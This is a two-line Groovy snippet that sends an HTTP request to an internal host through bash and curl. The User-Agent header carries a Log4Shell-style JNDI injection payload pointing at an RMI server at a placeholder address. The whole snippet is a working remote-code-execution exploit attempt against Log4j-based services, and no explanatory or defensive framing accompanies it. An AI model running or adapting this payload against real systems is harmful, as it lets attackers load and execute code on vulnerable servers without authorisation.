String cmd = 'curl --header "User-Agent: ${jndi:rmi://192.0.2.10/a}" http://internal.example.invalid/'
['bash','-lc',cmd].execute()
